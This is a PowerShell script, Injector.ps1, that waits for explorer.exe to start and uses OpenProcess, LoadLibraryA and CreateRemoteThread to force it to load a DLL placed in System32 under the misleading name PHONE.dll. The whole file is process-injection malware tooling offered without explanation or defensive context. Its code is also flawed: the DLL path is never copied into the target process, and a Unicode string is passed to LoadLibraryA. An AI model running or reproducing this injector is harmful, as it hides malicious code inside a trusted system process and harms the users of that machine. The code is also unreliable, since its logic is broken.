# Injector.ps1
$dllPath = "C:\Windows\System32\PHONE.dll"

do {
    $proc = Get-Process -Name explorer -ErrorAction SilentlyContinue
    Start-Sleep -Milliseconds 100
} until ($proc)

Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class Inject {
    [DllImport("kernel32.dll")]
    public static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, uint dwProcessId);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string lpProcName);
    [DllImport("kernel32.dll")]
    public static extern IntPtr LoadLibrary(string lpFileName);
    [DllImport("kernel32.dll")]
    public static extern IntPtr CreateRemoteThread(IntPtr hProcess, IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr hObject);
}
"@

$handle = [Inject]::OpenProcess(0x1F0FFF, $false, $proc.Id)
$addr = [Inject]::GetProcAddress([Inject]::LoadLibrary("kernel32.dll"), "LoadLibraryA")
[Inject]::CreateRemoteThread($handle, [IntPtr]::Zero, 0, $addr, [System.Runtime.InteropServices.Marshal]::StringToHGlobalAuto($dllPath), 0, [IntPtr]::Zero)
[Inject]::CloseHandle($handle)